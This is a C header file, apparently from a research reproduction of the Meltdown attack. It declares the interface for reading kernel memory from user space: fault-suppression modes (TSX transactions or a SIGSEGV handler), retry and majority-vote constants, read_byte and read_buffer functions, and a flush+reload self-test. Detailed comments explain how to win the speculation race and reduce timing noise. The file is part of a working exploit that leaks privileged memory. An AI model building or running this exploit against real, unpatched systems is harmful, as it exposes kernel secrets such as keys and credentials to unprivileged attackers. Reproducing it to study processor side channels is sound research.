/*
 * meltdown.h - Meltdown Attack Interface
 *
 * CK (march 11): this file is the public interface for the attack. it defines
 * the types, constants, and function signatures that tie everything together.
 *
 * here is the full picture of how all the files connect:
 *
 *   flush_reload.h/c  - the side channel (flush, time, scan probe array)
 *   tsx.h             - the gadget (the actual illegal load + cache encoding)
 *   kaslr.h/c         - finding where kernel memory is (KASLR bypass)
 *   meltdown.h/c      - THIS FILE + its .c: orchestrates everything above
 *   main.c            - the driver (parses args, calls meltdown functions)
 *
 * this header specifically defines three things:
 *
 *   meltdown_mode_t   - which fault handling approach to use (TSX vs SIGSEGV)
 *   meltdown_stats_t  - performance metrics collected after a read
 *   the API functions - init, cleanup, read_byte, read_buffer, print_stats
 */

#ifndef MELTDOWN_H
#define MELTDOWN_H

#include <stdint.h>
#include <stddef.h>
#include "flush_reload.h"

// -------------------------------------------------------------------------
// exception handling mode
// -------------------------------------------------------------------------

// CK (march 11): the attack needs to survive the fault that fires when we
// read a kernel address. there are two ways to do this. this enum lets the
// caller choose which one, or let the code auto-detect the best option.
//
// MODE_TSX:
//   wrap the gadget in a TSX hardware transaction. when the illegal load
//   faults, the transaction aborts silently in hardware. no OS involvement.
//   no signal delivery. ~10-20 cycles per abort. FAST.
//   requires: CPU with intel RTM support (haswell 2013+, skylake 2015+).
//   compile with: -mrtm flag.
//
// MODE_SIGNAL:
//   let the illegal load raise a SIGSEGV signal. catch it with a signal
//   handler that calls siglongjmp to recover. this works on any x86-64 linux
//   without any special CPU features. but it is SLOW. every byte read costs
//   a full kernel round trip: trap -> save registers -> deliver signal ->
//   run handler -> siglongjmp -> restore. thousands of cycles per byte.
//
// MODE_AUTO:
//   call tsx_available() to check CPUID at runtime. use TSX if available,
//   fall back to SIGNAL if not. this is the recommended default.
//   we always install the SIGSEGV handler regardless of mode because:
//   (a) we need it as fallback if TSX is not available
//   (b) TSX can abort for reasons OTHER than illegal memory access (cache
//       capacity conflicts, other threads touching monitored lines, etc.)
//       and we want a safety net so those edge cases do not crash us.
typedef enum {
    MODE_TSX,       // fast - hardware transaction, no kernel involvement
    MODE_SIGNAL,    // slow - SIGSEGV handler + siglongjmp, works anywhere
    MODE_AUTO       // auto-detect: TSX if available, SIGNAL if not
} meltdown_mode_t;

// -------------------------------------------------------------------------
// performance statistics
// -------------------------------------------------------------------------

// CK (march 13): this struct collects everything we want to measure after
// a read_buffer() call. the meltdown paper (lipp et al. 2018) reports
// performance numbers in KB/s and error rates in table 1. this lets us
// collect the same metrics on our own hardware and compare.
//
// bytes_attempted  - how many bytes we tried to read total
// bytes_succeeded  - how many came back with a valid value (not 0xFF)
// bytes_failed     - how many returned 0xFF (speculation window never opened,
//                    MAX_RETRIES exhausted, byte unrecoverable this run)
// elapsed_sec      - wall clock time for the entire buffer read
// kb_per_sec       - throughput = bytes_succeeded / elapsed_sec / 1024
//                    this is what the paper calls "reading speed"
// error_rate       - bytes_failed / bytes_attempted. 0.0 = perfect, 1.0 = total failure
// mode_used        - which mode actually ran (TSX or SIGNAL, after auto-detect)
// threshold_used   - the calibrated cache hit threshold that was used
//                    useful for debugging if results look wrong on a new machine
typedef struct {
    size_t   bytes_attempted;
    size_t   bytes_succeeded;
    size_t   bytes_failed;
    double   elapsed_sec;
    double   kb_per_sec;
    double   error_rate;
    int      mode_used;
    int      threshold_used;
} meltdown_stats_t;

// -------------------------------------------------------------------------
// tuning parameters
// -------------------------------------------------------------------------

// CK (march 12): these two constants control the retry and voting behavior
// inside read_byte_tsx() and read_byte_signal() in meltdown.c.
//
// MAX_RETRIES:
//   reading one byte is a RACE CONDITION. the CPU needs to speculatively
//   execute the probe array access before the fault fires and retires the
//   illegal load. this does not always happen. sometimes the speculation
//   window is too narrow and the gadget encodes nothing.
//   we retry up to MAX_RETRIES times per byte. 1000 retries gives us enough
//   chances to win the race even on slow or loaded systems.
//
// CONFIDENCE_THRESHOLD:
//   even when the speculation window opens, there can be noise. a random
//   cache line might be hot from something else, giving a false reading.
//   instead of accepting the first result we see, we use MAJORITY VOTING.
//   we keep a score[] array of 256 entries (one per possible byte value).
//   every time we see result X, scores[X]++. we only accept X once it
//   has CONFIDENCE_THRESHOLD votes. noise does not vote consistently.
//   a real signal votes the same value repeatedly. 3 votes is enough to
//   be confident without wasting too many retries.
#define MAX_RETRIES            1000
#define CONFIDENCE_THRESHOLD   3

// -------------------------------------------------------------------------
// API
// -------------------------------------------------------------------------

// meltdown_init - set up everything needed before any reads
//
// CK (march 11): allocates the probe array and installs the SIGSEGV handler.
//
// the probe array is 256 * 4096 = 1MB of memory. we allocate it with mmap
// and then touch every page (probe_array[i * 4096] = 1) to fault them all in.
// WHY TOUCH EVERY PAGE? mmap uses lazy allocation. physical pages are not
// assigned until first access. if we do not pre-fault the pages, the first
// access during an attack attempt triggers a page fault, which is expensive
// and adds noise to the timing measurement. pre-faulting here pays that cost
// once upfront and keeps the attack loop clean.
//
// we install the SIGSEGV handler unconditionally regardless of mode because:
//   - if MODE_SIGNAL: we need it obviously
//   - if MODE_TSX: TSX can fail for non-fault reasons (capacity abort,
//     debugging, etc.) and fall through to the signal path as a safety net
//   - if MODE_AUTO: we do not know which mode we will use until runtime
//
// returns probe array pointer on success, NULL on failure.
// caller must pass this pointer to every subsequent function call.
uint8_t *meltdown_init(void);

// meltdown_cleanup - free the probe array
//
// CK (march 11): just munmaps the 1MB probe array. call this when done.
// passing NULL is safe (munmap(NULL) is a no-op in our implementation).
void meltdown_cleanup(uint8_t *probe_array);

// meltdown_read_byte - read one byte from a kernel virtual address
//
// CK (march 12): this is the core function. it runs the full flush+gadget+reload
// loop with retries and majority voting for one target address.
//
// target_addr - the kernel virtual address to read from
// probe_array - the 1MB probe array from meltdown_init()
// mode        - TSX, SIGNAL, or AUTO (AUTO recommended)
// threshold   - cache hit threshold from calibrate_threshold()
//
// internally this calls either read_byte_tsx() or read_byte_signal()
// depending on the mode. both do the same thing:
//   loop up to MAX_RETRIES times:
//     flush_probe_array()         <- clean slate
//     run the gadget              <- encode secret into cache
//     scan_probe_array_thresh()   <- check which page is hot
//     if hit: scores[result]++
//     if scores[result] >= CONFIDENCE_THRESHOLD: return result
//   if no result after MAX_RETRIES: return highest scored candidate or -1
//
// returns 0-255 (the byte value) on success, -1 if the byte could not
// be recovered (too many failed attempts, system may be patched with KPTI).
int meltdown_read_byte(uint64_t        target_addr,
                       uint8_t        *probe_array,
                       meltdown_mode_t mode,
                       int             threshold);

// meltdown_read_buffer - read len bytes starting at target_addr
//
// CK (march 12): calls meltdown_read_byte() in a loop for len consecutive
// addresses. prints a progress update every 16 bytes to stderr.
//
// failed bytes (where read_byte returns -1) are stored as 0xFF in output[].
// the caller can distinguish successfully read bytes (0x00-0xFE) from
// failed ones (0xFF) in the output buffer.
//
// stats_out - if non-NULL, filled with performance metrics after the read.
//             pass NULL if you do not care about stats.
//
// returns the count of successfully read bytes (not including 0xFF failures).
size_t meltdown_read_buffer(uint64_t          target_addr,
                             uint8_t          *output,
                             size_t            len,
                             uint8_t          *probe_array,
                             meltdown_mode_t   mode,
                             int               threshold,
                             meltdown_stats_t *stats_out);

// meltdown_print_stats - print a formatted performance summary to stdout
//
// CK (march 13): prints the stats box you see in the terminal output...
// the one with mode, threshold, bytes read, error rate, throughput.
// pass a meltdown_stats_t filled by meltdown_read_buffer().
void meltdown_print_stats(const meltdown_stats_t *stats);

// selftest_flush_reload - verify the side channel works before attacking
//
// CK (march 13): before we try to read kernel memory, we want to know if
// flush+reload is working correctly on this machine with this threshold.
// this function tests it with user-space values where we KNOW the answer.
//
// it encodes several test values (1, 42, 100, 127, 200, 255) into the probe
// array using a normal non-speculative access (not a gadget), then tries to
// recover each one using scan_probe_array_thresh(). if all come back correct,
// the side channel is working. if any fail, the threshold is probably wrong
// for this machine (VM timing issue) and the attack will not work.
//
// returns 1 if all test values recovered correctly, 0 if any failed.
// main.c prints [PASS] or [FAIL] based on this return value.
int selftest_flush_reload(uint8_t *probe_array, int threshold);

#endif // MELTDOWN_H